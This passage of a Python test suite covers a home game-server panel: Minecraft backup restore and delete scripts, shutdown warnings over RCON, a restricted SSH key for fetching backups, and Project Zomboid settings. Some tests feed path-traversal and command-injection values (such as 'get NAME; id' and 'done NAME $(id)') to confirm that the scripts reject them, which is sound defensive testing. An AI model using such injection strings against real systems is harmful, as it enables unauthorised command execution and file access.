    setattr(PaperTest, _name, None)  # those are for a Fabric server


class DoormanTest(unittest.TestCase):
    """The stand-in that answers on Minecraft's port while Minecraft is off."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.file, self.port = os.path.join(tmp.name, "notice"), free_port()
        with open(self.file, "w") as f:
            f.write("oakcraft is restarting.\n")
        self.process = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/doorman.py"], stdout=subprocess.PIPE, text=True,
                                        env={"DOORMAN_PORT": str(self.port), "NOTICE_FILE": self.file})
        self.addCleanup(self.process.communicate)
        self.addCleanup(self.process.terminate)
        self.assertTrue(self.process.stdout.readline(), "the stand-in didn't start")

    def join(self, wants):
        conn = socket.create_connection(("127.0.0.1", self.port), timeout=5)
        self.addCleanup(conn.close)
        hello = b"\0" + panel.varint(779) + panel.varint(9) + b"localhost" + struct.pack(">H", 25565) + panel.varint(wants)
        conn.sendall(panel.varint(len(hello)) + hello)
        return conn

    def test_server_list(self):
        conn = self.join(1)
        conn.sendall(b"\1\0")
        reply = io.BytesIO(doorman.packet(conn))
        self.assertEqual(reply.read(1), b"\0")
        self.assertEqual(json.loads(reply.read()[doorman_skip(reply.getvalue()):])["description"]["text"], "oakcraft is restarting.")
        conn.sendall(b"\x09\1" + b"12345678")
        self.assertEqual(doorman.packet(conn), b"\1" + b"12345678")

    def test_joining(self):
        os.utime(self.file, (1, 1))  # an old reason isn't used
        conn = self.join(2)
        conn.sendall(b"\5\0abcd")
        self.assertIn(b"offline right now", doorman.packet(conn))

    def test_rubbish_does_not_stop_it(self):
        for rubbish in (b"\xfe\1", b"\xff" * 50, b"GET / HTTP/1.1\r\n\r\n", b"\2\0\xff", b"", b"\1\0"):
            with socket.create_connection(("127.0.0.1", self.port), timeout=5) as conn:
                conn.sendall(rubbish)
        self.test_server_list()


def doorman_skip(body):
    """How many bytes the text's length takes, after the packet id."""
    return 1 if body[1] < 0x80 else 2


class RestoreTest(unittest.TestCase):
    """Runs the real restore script on a made-up world in a temporary folder."""

    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.base = os.path.join(tmp.name, "mc")
        self.bin = os.path.join(tmp.name, "bin")
        os.makedirs(self.base + "/server")
        os.makedirs(self.base + "/backups")
        os.mkdir(self.bin)
        open(self.base + "/backups/.lock", "w").close()
        self.tool("runuser", 'shift 3; exec "$@"')
        self.tool("install", 'mkdir -p "${@: -1}"')
        self.tool("systemctl", f'S={self.base}/running; echo "$*" >> {self.base}/calls\n'
                               'case "$1" in is-active) [ -e $S ];; stop) rm -f $S;; start) touch $S;; esac')
        self.world("old")
        os.makedirs(self.base + "/server/world/region")
        with gzip.open(self.base + "/server/world/level.dat", "wb") as f:
            f.write(b"level")
        with open(self.base + "/server/world/region/r.0.0.mca", "w") as f:
            f.write("x")
        sh = ("cd %s && tar -czf backups/server-2026-01-01-00-00.tar.gz server && cd backups && "
              "sha256sum server-2026-01-01-00-00.tar.gz > server-2026-01-01-00-00.tar.gz.sha256")
        subprocess.run(["bash", "-c", sh % self.base], check=True)
        self.world("new")
        open(self.base + "/running", "w").close()

    def tool(self, name, text):
        path = os.path.join(self.bin, name)
        with open(path, "w") as f:
            f.write("#!/bin/bash\n" + text + "\n")
        os.chmod(path, 0o755)

    def world(self, text=None, folder="server"):
        path = f"{self.base}/{folder}/server.properties"
        if text is None:
            with open(path) as f:
                return f.read()
        with open(path, "w") as f:
            f.write(text)

    def restore(self, ident="2026-01-01-00-00"):
        return subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-restore.sh"), ident], text=True,
                              capture_output=True, env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base, "NOTICE_FILE": os.environ.get("NOTICE_FILE", "/none")})

    def aside(self):
        return [n for n in os.listdir(self.base) if n.startswith("server-before-restore-")]

    def unchanged(self, result):
        self.assertNotEqual(result.returncode, 0, result.stdout)
        self.assertEqual(self.world(), "new")
        self.assertEqual(self.aside(), [])
        self.assertTrue(os.path.exists(self.base + "/running"))
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith(".restore")])

    def test_restore_keeps_the_current_world(self):
        result = self.restore()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertEqual(self.world(), "old")
        self.assertEqual(self.world(folder=self.aside()[0]), "new")
        self.assertTrue(os.path.exists(self.base + "/running"))
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith(".restore")])

    def test_root_only_stops_and_starts_the_server(self):
        """The server's own user can change what's in its folder, and put links there. So nothing there is moved, read or deleted as root."""
        self.tool("runuser", 'shift 3; AS_USER=yes exec "$@"')
        for name in ("mv", "rm", "tar", "find", "sed", "du", "flock", "gzip", "sha256sum"):
            self.tool(name, f'[ "$AS_USER" = yes ] || {{ echo "{name} $*" >> {self.base}/as-root; exit 1; }}\nexec /usr/bin/{name} "$@"')
        self.tool("systemctl", f'S={self.base}/running\ncase "$1" in is-active) [ -e $S ];; stop) /usr/bin/rm -f $S; /usr/bin/flock -n {self.base}/backups/.lock true || echo held > {self.base}/lock;; start) touch $S;; esac')
        for run in (lambda: self.restore(), lambda: subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-restore.sh"), "--check", "newest"], text=True, capture_output=True,
                                                                   env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base})):
            result = run()
            self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertFalse(os.path.exists(self.base + "/as-root"))
        self.assertEqual(self.world(), "old")
        self.assertTrue(os.path.exists(self.base + "/lock"))  # a backup can't begin halfway
        with open(self.base + "/backups/.lock") as lock:
            fcntl.flock(lock, fcntl.LOCK_EX)
            result = self.restore()
            self.assertIn("a backup is running", result.stdout)
            self.unchanged_since(result)

    def unchanged_since(self, result):
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual((self.world(), len(self.aside())), ("old", 1))
        self.assertTrue(os.path.exists(self.base + "/running"))

    def test_check_changes_nothing(self):
        def check(which="2026-01-01-00-00"):
            return subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-restore.sh"), "--check", which],
                                  text=True, capture_output=True,
                                  env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base})
        result = check()
        self.assertEqual(result.returncode, 0, result.stdout + result.stderr)
        self.assertIn("Nothing was changed", result.stdout)
        self.assertEqual((self.world(), self.aside()), ("new", []))
        self.assertFalse(os.path.exists(self.base + "/calls"))  # systemctl was never used
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith(".restore")])
        with open(self.base + "/backups/server-2026-01-01-00-00.tar.gz", "ab") as f:
            f.write(b"x")
        self.unchanged(check())
        self.assertIn("ERROR: server-2026-01-01-00-00.tar.gz didn't pass its test", check("newest").stdout)

    def test_monthly_check(self):
        def check(name, change):
            """A newer backup with something wrong in it, or nothing."""
            subprocess.run(["bash", "-c", f"cd {self.base} && {change} && tar -czf backups/{name} server && cd backups && sha256sum {name} > {name}.sha256"], check=True)
            return subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-restore.sh"), "--check", "newest"], text=True, capture_output=True,
                                  env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base})
        good = check("server-2026-01-02-00-00.tar.gz", "true")
        self.assertIn("OK: server-2026-01-02-00-00.tar.gz is intact", good.stdout, good.stderr)
        for day, change, said in (("03", "rm server/world/region/*", "is empty"), ("04", "echo x > server/world/level.dat", "damaged")):
            bad = check(f"server-2026-01-{day}-00-00.tar.gz", change)
            self.assertNotEqual(bad.returncode, 0)
            self.assertIn(said, bad.stdout)
            self.assertTrue(bad.stdout.splitlines()[-1].startswith(f"ERROR: server-2026-01-{day}"), bad.stdout)
        self.assertFalse([n for n in os.listdir(self.base) if n.startswith(".restore")])
        self.assertTrue(os.path.exists(self.base + "/running"))

    def test_save_before_stop(self):
        os.makedirs(self.base + "/tools/mcrcon")
        with open(self.base + "/tools/rcon.pass", "w") as f:
            f.write("pw")
        tool = self.base + "/tools/mcrcon/mcrcon"

        def save(code, pid="1"):
            with open(tool, "w") as f:
                f.write(f'#!/bin/bash\necho "$MCRCON_PASS $*" >> {self.base}/saves\nexit {code}\n')
            os.chmod(tool, 0o755)
            return subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-save.sh")], text=True, capture_output=True,
                                  env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base, "MAINPID": pid, "NOTICE_FILE": self.base + "/notice"})
        self.assertIn("World saved", save(0).stdout)
        self.assertIn("ERROR", save(1).stdout)
        self.assertEqual(save(0, "").stdout, "")  # already exited
        with open(self.base + "/saves") as f:
            self.assertEqual(f.read(), "pw list\npw kick @a The server is closing. Try again in a few minutes.\npw save-all flush\n" * 2)
        with open(self.base + "/notice", "w") as f:
            f.write("oakcraft is restarting.\n")
        save(0)
        with open(self.base + "/saves") as f:
            self.assertIn("pw kick @a oakcraft is restarting.\npw save", f.read())

    def test_everyone_is_warned(self):
        os.makedirs(self.base + "/tools/mcrcon")
        with open(self.base + "/tools/rcon.pass", "w") as f:
            f.write("pw")
        tool = self.base + "/tools/mcrcon/mcrcon"
        with open(tool, "w") as f:
            f.write(f'#!/bin/bash\necho "$*" >> {self.base}/saves\n[ "$1" = list ] && echo "There are $(cat {self.base}/online) of a max of 20 players online: x"\nexit 0\n')
        os.chmod(tool, 0o755)
        self.tool("sleep", f'echo "sleep $1" >> {self.base}/saves')
        self.tool("logger", f'echo "$*" >> {self.base}/logged')
        notice = self.base + "/notice"

        def stop(online, why=None, jobs=""):
            for path, text in ((self.base + "/online", online), (self.base + "/saves", ""), (notice, why)):
                if text is None:
                    if os.path.exists(path):
                        os.remove(path)
                else:
                    with open(path, "w") as f:
                        f.write(text)
            self.tool("systemctl", f'[ "$1" = list-jobs ] && echo "{jobs}"')
            subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-save.sh")], check=True, capture_output=True,
                           env={"PATH": self.bin + ":/usr/bin:/bin", "MC_BASE": self.base, "MAINPID": "1", "NOTICE_FILE": notice})
            with open(self.base + "/saves") as f:
                lines = [line for line in f.read().splitlines() if line != "list"]
            return ["".join(part["text"] for part in json.loads(line[12:])) if line.startswith("tellraw @a ") else line for line in
                    (line.replace("tellraw @a ", "tellraw @a  ", 1) for line in lines)]
        self.assertEqual(stop("2"), ["[Server] The server closes in 30 seconds. The world is saved first.", "sleep 20",
                                     "[Server] The server closes in 10 seconds.", "sleep 5", "[Server] The server closes in 5 seconds.", "sleep 5",
                                     "kick @a The server is closing. Try again in a few minutes.", "save-all flush"])
        with open(self.base + "/logged") as f:
            self.assertEqual(f.readline(), "-t mc-tell -- [Server] The server closes in 30 seconds. The world is saved first.\n")
        self.assertEqual(len(stop("0")), 2)  # nobody to warn
        self.assertIn("goes back to an earlier backup in 30 seconds. What you do from now on won't be kept.", stop("1", "oakcraft is going back to an earlier backup. Try")[0])
        lines = stop("1", "oakcraft is restarting.", "12 reboot.target start waiting")
        self.assertIn("The computer it runs on is restarting, and", lines[0])
        self.assertIn("kick @a The computer the server runs on is restarting. Try", lines[-2])
        lines = stop("1", None, "7 minecraft.service restart running")
        self.assertEqual((lines[0], lines[-2]), ("[Server] The server restarts in 30 seconds. The world is saved first.", "kick @a The server is restarting. Try again in a minute."))
        self.assertIn('is restarting. Reason: a \'new\' mod.', stop("1", 'oakcraft is restarting. Reason: a "new" mod.')[0])
        self.tool("ps", "echo 5")  # the server only runs since 5 seconds, so a reason from a minute ago was about the last stop
        self.tool("stat", "echo $(($(date +%s) - 60))")
        self.assertIn("The server is closing.", stop("0", "oakcraft is restarting.")[0])
        self.tool("stat", "date +%s")
        self.assertIn("kick @a oakcraft is restarting.", stop("0", "oakcraft is restarting.")[0])
        with open(self.base + "/warned", "w"):
            pass
        self.assertEqual(len(stop("1")), 2)  # the panel did it

    def test_failed_restore_tells_players(self):
        os.makedirs(self.base + "/tools/mcrcon")
        with open(self.base + "/tools/rcon.pass", "w") as f:
            f.write("pw")
        with open(self.base + "/tools/mcrcon/mcrcon", "w") as f:
            f.write(f'#!/bin/bash\necho "$*" >> {self.base}/saves\necho "There are 1 of a max of 20 players online: x"\n')
        os.chmod(self.base + "/tools/mcrcon/mcrcon", 0o755)
        self.tool("logger", "")
        with open(self.base + "/notice", "w") as f:
            f.write("oakcraft is going back to an earlier backup. Try again in a few minutes.")
        os.environ["NOTICE_FILE"] = self.base + "/notice"
        self.addCleanup(os.environ.pop, "NOTICE_FILE")
        self.assertEqual(self.restore().returncode, 0)
        self.assertFalse(os.path.exists(self.base + "/saves"))
        self.unchanged_after_damage()

    def unchanged_after_damage(self):
        with open(self.base + "/backups/server-2026-01-01-00-00.tar.gz", "ab") as f:
            f.write(b"x")
        self.assertNotEqual(self.restore().returncode, 0)
        with open(self.base + "/saves") as f:
            self.assertIn("Never mind, the server stays as it is.", f.read())

    def test_stopped_server_stays_stopped(self):
        os.remove(self.base + "/running")
        self.assertEqual(self.restore().returncode, 0)
        self.assertFalse(os.path.exists(self.base + "/running"))

    def test_damaged_backup_never_stops_the_server(self):
        with open(self.base + "/backups/server-2026-01-01-00-00.tar.gz", "r+b") as f:
            f.seek(30)
            f.write(b"\xff\xff")
        self.unchanged(self.restore())
        if os.path.exists(self.base + "/calls"):
            with open(self.base + "/calls") as f:
                self.assertNotIn("stop", f.read())

    def test_failed_swap_is_undone(self):
        self.tool("mv", 'case "$*" in *.restore-*/server\\ */mc/server) exit 1;; esac; exec /usr/bin/mv "$@"')
        self.unchanged(self.restore())

    def test_lock_and_names(self):
        lock = subprocess.Popen(["flock", self.base + "/backups/.lock", "sh", "-c", "echo locked; read x"],
                                stdin=subprocess.PIPE, stdout=subprocess.PIPE, text=True)
        self.assertEqual(lock.stdout.readline(), "locked\n")
        self.unchanged(self.restore())
        lock.communicate("\n")
        self.unchanged(self.restore("../../etc"))
        self.unchanged(self.restore("2025-01-01-00-00"))

    def test_backup_list(self):
        open(self.base + "/backups/server-2026-02-02-00-00.tar.gz", "w").close()  # no checksum: not checked yet
        out = subprocess.run(["bash", os.path.join(ROOT, "deploy/list-backups.sh"), self.base + "/backups"],
                             capture_output=True, text=True).stdout
        self.assertRegex(out, r"^server-2026-01-01-00-00\.tar\.gz \d+\n$")

    def test_delete_takes_one_backup_and_never_the_last(self):
        def delete(ident):
            return subprocess.run(["bash", os.path.join(ROOT, "deploy/mc-delete.sh"), ident], text=True, capture_output=True,
                                  env={"PATH": "/usr/bin:/bin", "MC_BASE": self.base})
        def names(folder):
            return sorted(n for n in os.listdir(f"{self.base}/{folder}") if n.startswith("server-"))
        first = "server-2026-01-01-00-00.tar.gz"
        os.makedirs(self.base + "/kept-backups", exist_ok=True)
        self.assertIn("only backup left", delete("2026-01-01-00-00").stdout)
        for folder, ident in (("backups", "2026-01-02-00-00"), ("backups", "2026-01-03-00-00"), ("kept-backups", "2026-01-03-00-00")):
            for end in ("", ".sha256"):
                shutil.copy(f"{self.base}/backups/{first}{end}", f"{self.base}/{folder}/server-{ident}.tar.gz{end}")
        with open(self.base + "/backups/server-2026-01-04-00-00.tar.gz", "w") as f:
            f.write("never checked")
        everything = names("backups"), names("kept-backups")
        for wrong in ("", "../server", "2026-01-09-00-00", "2026-01-04-00-00", "2026-01-0?-00-00"):
            self.assertNotEqual(delete(wrong).returncode, 0, wrong)
        with open(self.base + "/backups/.lock") as lock:
            fcntl.flock(lock, fcntl.LOCK_EX)
            self.assertIn("is running", delete("2026-01-03-00-00").stdout)
        self.assertEqual((names("backups"), names("kept-backups")), everything)
        self.assertEqual(delete("2026-01-03-00-00").returncode, 0)
        self.assertEqual(names("kept-backups"), [])
        self.assertEqual(names("backups"), [n for n in everything[0] if "01-03" not in n])
        self.assertEqual(delete("2026-01-01-00-00").returncode, 0)
        self.assertNotEqual(delete("2026-01-02-00-00").returncode, 0)  # now it's the last one
        self.assertEqual(self.world(), "new")

    def test_a_kept_backup_can_be_restored(self):
        os.rename(self.base + "/backups", self.base + "/kept-backups")
        os.mkdir(self.base + "/backups")
        open(self.base + "/backups/.lock", "w").close()
        out = subprocess.run(["bash", os.path.join(ROOT, "deploy/list-backups.sh"), self.base + "/backups", self.base + "/kept-backups"],
                             capture_output=True, text=True).stdout
        self.assertRegex(out, r"^kept/server-2026-01-01-00-00\.tar\.gz \d+\n$")
        self.assertEqual(self.restore().returncode, 0)
        self.assertEqual(self.world(), "old")

    @unittest.skipUnless(os.path.exists("/usr/sbin/sshd"), "needs sshd")
    def test_deskpc_key_can_only_fetch_backups(self):
        """A real SSH server on a spare port, with the same rules copies.sh installs."""
        d = os.path.dirname(self.base)
        for name in ("host", "deskpc"):
            subprocess.run(["ssh-keygen", "-q", "-t", "ed25519", "-N", "", "-f", f"{d}/{name}"], check=True)
        with open(f"{d}/deskpc.pub") as f, open(f"{d}/keys", "w") as out:
            out.write("restrict " + " ".join(f.read().split()[:2]) + " deskpc\n")
        self.tool("logger", f'echo "$*" >> {self.base}/logged')
        self.tool("wrapper", f'export MC_BASE={self.base} PATH={self.bin}:/usr/bin:/bin COPIES_KEYS={d}/keys\n'
                             f'exec bash {ROOT}/deploy/send-backup.sh')
        with open(os.path.join(ROOT, "deploy/copies.sh")) as f:
            rules = re.search(r"<<CONF\n(.*?)CONF\n", f.read(), re.S)[1]
        user, port = subprocess.run(["id", "-un"], capture_output=True, text=True).stdout.strip(), free_port()
        rules = (rules.replace("$MC_USER", user).replace("$keys", f"{d}/keys")
                 .replace("/opt/classypanel/send-backup.sh", f"{self.bin}/wrapper"))
        with open(f"{d}/sshd", "w") as f:
            f.write(f"Port {port}\nListenAddress 127.0.0.1\nHostKey {d}/host\nPidFile none\nStrictModes no\n{rules}")
        server = subprocess.Popen(["/usr/sbin/sshd", "-D", "-e", "-f", f"{d}/sshd"], stderr=subprocess.PIPE, text=True)
        self.addCleanup(server.communicate)
        self.addCleanup(server.terminate)
        self.assertIn("listening", server.stderr.readline())

        def ssh(*command, options=()):
            return subprocess.run(["ssh", "-n", "-F", "none", "-i", f"{d}/deskpc", "-p", str(port), "-o", "BatchMode=yes",
                                   "-o", "IdentitiesOnly=yes", "-o", "StrictHostKeyChecking=no", "-o",
                                   "UserKnownHostsFile=/dev/null", "-o", "LogLevel=ERROR", *options,
                                   f"{user}@127.0.0.1", *command], capture_output=True, timeout=20)
        name = "server-2026-01-01-00-00.tar.gz"
        open(self.base + "/backups/server-2026-02-02-00-00.tar.gz", "w").close()  # not checked, so not offered
        with open(f"{self.base}/backups/{name}", "rb") as f:
            original = f.read()
        result = ssh("newest")
        self.assertEqual(result.stdout.decode().split(),
                         [name, str(len(original)), hashlib.sha256(original).hexdigest()], result.stderr)
        self.assertEqual(ssh("get " + name).stdout, original)
        self.assertEqual(ssh(f"done {name} 3").returncode, 0)
        self.assertEqual(ssh("failed").returncode, 0)
        with open(self.base + "/logged") as f:
            self.assertEqual([line.split(" a verified")[0].split(" could")[0] for line in f], ["-t mc-offsite OK: deskpc has", "-t mc-offsite ERROR: deskpc"])
        for bad in ("", "id", "get ../server/server.properties", "get server-2026-02-02-00-00.tar.gz",
                    f"get {name}; id", f"done {name} $(id)", "newest; id"):
            result = ssh(*([bad] if bad else []))
            self.assertNotEqual(result.returncode, 0, bad)
            self.assertEqual(result.stdout, b"", bad)


class ZomboidTest(unittest.TestCase):
    """A Project Zomboid server, through games.py: its player count, its console and messages to players."""
    more_env = {}

    def settings(self, config):
        zomboid = config["servers"][0]
        zomboid.update(id="zomboid", tab="zomboid", name="knoxtown", players="zomboid", max_players=16, log_tags=[], hide_lines=None)
        for key in ("files_socket", "updates_socket", "download_socket", "test_unit", "copy_tag", "copy_to"):
            zomboid.pop(key, None)
        del config["servers"][1:]


for _name in ("setUp", "launch", "stop", "put", "calls", "ask", "sign_in"):
    setattr(ZomboidTest, _name, getattr(PanelTest, _name))


def _zomboid_tests():
    def test_players_come_from_its_console(self):
        self.sign_in()
        self.game.online = 2
        state = self.ask("/api/state?server=zomboid")[1]
        self.assertEqual((state["status"], state["players"]["online"], state["players"]["max"], state["players"]["names"]),
                         ("online", 2, 16, ["classy117", "classy117"]))
        self.assertIn("players", self.game.commands)

    def test_it_only_offers_what_it_can_do(self):
        self.sign_in()
        can = self.ask("/api/about")[1]["servers"][0]["can"]
        self.assertEqual(set(can), {"power", "count", "console", "backups", "restore", "schedule"})
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "read"})[0], 404)
        self.assertEqual(self.ask("/api/zomboid/player", {"do": "op", "name": "classy117"})[0], 404)

    def test_what_it_was_started_with_stays_out_of_the_console(self):
        self.sign_in()
        texts = ["pzexe: arg: -adminpassword", "pzexe: arg: hunter2", "LOG  : General      f:0> hello there"]
        lines = "".join(json.dumps({"__CURSOR": "s=1;i=1", "__REALTIME_TIMESTAMP": "6000000", "_SYSTEMD_UNIT": "zomboid.service", "MESSAGE": text}) + "\n" for text in texts)
        self.put("journal", lines)
        self.put("chat", lines)
        for answer in (self.ask("/api/state?server=zomboid")[1]["log"], self.ask("/api/zomboid/search?q=arg")[1]):
            self.assertNotIn("hunter2", json.dumps(answer))
        self.assertEqual([line["text"] for line in self.ask("/api/state?server=zomboid")[1]["log"]["lines"]], texts[2:])

    def test_quit_goes_through_the_button(self):
        self.sign_in()
        status, reply = self.ask("/api/zomboid/command", {"command": "quit"})
        self.assertEqual(status, 409)
        self.assertIn("stop button", reply["error"])
        self.assertNotIn("quit", self.game.commands)
        self.assertEqual(self.ask("/api/zomboid/command", {"command": "stop"})[0], 200)  # not a zomboid command, so it goes through

    def test_messages_go_across_the_screen(self):
        import games
        self.assertEqual(games.of({"players": "zomboid"}).tell_command('the "server" restarts'), "servermsg \"the 'server' restarts\"")
        self.assertIsNone(games.of({"players": "zomboid"}).tell_command("hi", "classy117"))
        self.assertIsNone(games.of({"players": "unknown"}).tell_command("hi"))
    return locals()


for _name, _test in _zomboid_tests().items():
    setattr(ZomboidTest, _name, _test)


# In the shape Zomboid writes them, with words of our own.
PZ_INI = """# People can fight
PVP=true

# How many fit. Min: 1 Max: 254 Default: 32
MaxPlayers=16

PublicName=knox = "town"

# What to do: 1 - ban, 2 - kick, 3 - write, 4 - mute
BadWordPolicy=3

# Nobody but the panel
RCONPassword=rcon-secret

RCONPort=27015

# A bot
DiscordToken=very-secret
"""
PZ_LUA = """SandboxVars = {
    VERSION = 6,
    -- How many. Default = Normal
    -- 1 = Insane
    -- 4 = Normal
    Zombies = 4,
    -- More is more. Min: 0.00 Max: 4.00 Default: 0.60
    FoodLootNew = 0.6,
    -- A list
    RemovalList = "Base.Hat",
    StartDay = 9,
    SomeTable = {
        -- Min: -1 Max: 100 Default: 25
        Thumpers = 25,
        Loud = true,
    },
}
"""


def rest_of_character(worn, hours, killed, body=()):
    """What the game writes in a character's save after their hair: what they carry, and which of that they wear."""
    text = lambda words: struct.pack(">h", len(words)) + words.encode()  # noqa: E731

    def item(look, copies=1):
        data = struct.pack(">hbi", 7, 1, 99) + bytes([4 | (8 if look else 0)]) + b"\x0a" + look + b"more"
        return struct.pack(">ii", copies, len(data)) + data + struct.pack(">i", 1) * (copies - 1)  # the first one's number is in its own part

    def visual(name, tint=(), choice=None):
        return bytes([bool(tint) | (4 if choice is not None else 0)]) + text("Base." + name) + text("") + text(name) + bytes(tint) + (bytes([choice]) if choice is not None else b"") + b"\2\0\0" + bytes(5)
    out = bytes(3) + bytes([len(body)]) + b"".join(visual(name) for name in body) + text("") + bytes([4 | 2, 90, 60, 40, 90, 60, 40]) + text("none") + b"\1" + struct.pack(">h", len(worn) + 1) + item(b"", 3) + b"".join(item(visual(name, **more)) for name, more in worn)
    out += b"\1" + struct.pack(">i", 50) + b"skills \1\0\x08base:x" + bytes(20) + struct.pack(">di", hours, killed) + bytes([len(worn)])  # with something that only looks like it
    return out + b"".join(text("base:hat") + struct.pack(">h", 3 + n) for n in range(len(worn))) + bytes(30)


class ZomboidSettingsTest(unittest.TestCase):
    """The settings pages: the real panel and the real zomboid.py, with files like the game's."""

    def settings(self, config):
        ZomboidTest.settings(self, config)
        config["servers"][0]["options_socket"] = os.path.join(self.dir, "zomboid.sock")
        self.more_env = {"CLASSYPANEL_ROUTER": os.path.join(self.dir, "router.sock")}

    def setUp(self):
        PanelTest.setUp(self)
        base = f"{self.dir}/pz"
        os.makedirs(f"{base}/data/Server")
        os.makedirs(f"{base}/server/media/lua/shared/Sandbox")
        self.ini, self.lua = f"{base}/data/Server/knox.ini", f"{base}/data/Server/knox_SandboxVars.lua"
        for path, text in ((f"{base}/name", "knox\n"), (self.ini, PZ_INI), (self.lua, PZ_LUA),
                           (f"{base}/server/media/lua/shared/Sandbox/Apocalypse.lua", PZ_LUA.replace("SandboxVars =", "return")),
                           (f"{base}/server/media/lua/shared/Sandbox/Easy.lua", "return {\n    VERSION = 6,\n    FoodLootNew = 2.0,\n}\n")):
            with open(path, "w") as f:
                f.write(text)
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/zomboid.py"], stdout=subprocess.PIPE, text=True,
                                  env={"PZ_BASE": base, "ZOMBOID_SOCKET": f"{self.dir}/zomboid.sock"})
        self.addCleanup(lambda: (helper.kill(), helper.communicate()))
        self.assertEqual(helper.stdout.readline(), "ready\n")

    def read(self, path):
        with open(path) as f:
            return f.read()

    def save(self, which, **changes):
        return self.ask("/api/zomboid/options", {"op": "save", "which": which, "set": {k.replace("__", "."): v for k, v in changes.items()}})

    def test_it_reads_what_the_game_wrote(self):
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "read"})[0], 401)
        folder = f"{self.dir}/pz/data/Saves/Multiplayer/knox/map"
        os.makedirs(folder)
        with open(folder + "/1_1.bin", "wb") as f:
            f.write(bytes(5000))
        self.assertEqual(panel.ask_helper(f"{self.dir}/zomboid.sock", {"op": "room"}), {"worlds": 5000, "version": None})
        self.sign_in()
        self.assertIn("options", self.ask("/api/state")[1]["can"])
        status, found = self.ask("/api/zomboid/options", {"op": "read"})
        self.assertEqual(status, 200)
        self.assertNotRegex(json.dumps(found), "(very|rcon)-secret")
        game, world = ({item["key"]: item for item in found[which]} for which in ("game", "world"))
        self.assertEqual(set(game), {"PVP", "MaxPlayers", "PublicName", "BadWordPolicy", "DiscordToken"})
        self.assertEqual((game["PVP"]["kind"], game["PVP"]["about"], game["PVP"]["later"]), ("switch", "People can fight", False))
        self.assertEqual([game["MaxPlayers"][k] for k in ("kind", "low", "high", "usual", "later", "about")], ["number", 1, 254, "32", True, "How many fit."])
        self.assertEqual((game["DiscordToken"]["set"], game["DiscordToken"]["value"], game["BadWordPolicy"]["kind"]), (True, "", "menu"))
        self.assertEqual(set(world), {"Zombies", "FoodLootNew", "RemovalList", "StartDay", "SomeTable.Thumpers", "SomeTable.Loud"})
        self.assertEqual((world["Zombies"]["choices"], world["Zombies"]["usual"], world["Zombies"]["about"]), ([["1", "Insane"], ["4", "Normal"]], "4", "How many."))
        self.assertEqual(found["presets"], ["Apocalypse", "Easy"])
        values = self.ask("/api/zomboid/options", {"op": "preset", "name": "Easy"})[1]["values"]
        self.assertEqual((values["FoodLootNew"], values["Zombies"]), ("2.0", "4"))  # what it leaves out is as in the first one
        self.assertEqual(self.ask("/api/zomboid/options", {"op": "preset", "name": "../../../../../name"})[0], 404)
        self.assertEqual(self.ask("/api/state")[1]["players"]["max"], 16)

    def test_friends_from_anywhere_need_both_ports(self):
        router = FakeRouter(self)
        helper = subprocess.Popen([sys.executable, "-I", f"{ROOT}/app/router.py"], stdout=subprocess.PIPE, text=True, env={**router.env, "ROUTER_SOCKET": self.more_env["CLASSYPANEL_ROUTER"]})
        self.addCleanup(lambda: (helper.kill(), helper.communicate()))
        self.assertEqual(helper.stdout.readline(), "ready\n")
        self.sign_in()
        status, found = self.ask("/api/zomboid/far", {"do": "on"})
        self.assertEqual((status, found["on"], found["tries"], found["ports"]), (200, True, False, [[16261, "UDP"], [16262, "UDP"]]), found)
        self.assertEqual(sorted(router.lines), [("16261", "UDP"), ("16262", "UDP")])
        self.assertEqual(self.ask("/api/zomboid/files", {"op": "players"})[1]["join"]["outside"], "1.2.3.4")
        self.ask("/api/zomboid/far", {"do": "off"})
        self.assertEqual(router.lines, {})

    def test_how_the_game_comes(self):
        self.sign_in()
        found = self.ask("/api/zomboid/options", {"op": "read"})[1]
        usual = {which + ":" + item["key"]: item.get("usual") for which in ("game", "world") for item in found[which]}
        self.assertEqual((usual["game:PVP"], usual["game:BadWordPolicy"], usual["game:DiscordToken"], usual["game:PublicName"]), ("true", "3", "", 'knox = "town"'))  # a name of its own is no change
        self.assertEqual((usual["world:Zombies"], usual["world:RemovalList"]), ("4", "Base.Hat"))  # what no comment says is as in the first preset

    def test_the_last_day_of_zomboid(self):
        self.sign_in()
        self.stop()
        with open(os.path.join(self.dir, "config")) as f:
            config = json.load(f)
        self.put("config", json.dumps({**config, "watch_seconds": 0.05, "history_seconds": 0.2}))
        self.launch()
        points = []
        for _ in range(200):
            points = self.ask("/api/zomboid/history")[1]["points"]
            if len([p for p in points if p[2] is not None]) > 2:
                break
            time.sleep(0.05)
        self.assertGreater(len(points), 2)
        self.assertEqual(points[-1][2], self.game.online)  # enough for the graph on the overview, like minecraft's

    def test_what_there_is_to_give(self):
        media = f"{self.dir}/pz/server/media"
        mod = f"{self.dir}/pz/server/steamapps/workshop/content/108600/1000001/mods/it/42/media"
        for path, text in ((f"{media}/lua/shared/Translate/EN/ItemName.json", '{"Base.Axe": "Fire Axe", "Base.Axe_Old": "Fire Axe", "Base.Hole": "Hole", "Base.Secret": "Secret"}'),
                           (f"{media}/lua/shared/Translate/EN/IG_UI.json", '{"IGUI_VehicleNameVan": "Big Van"}'),
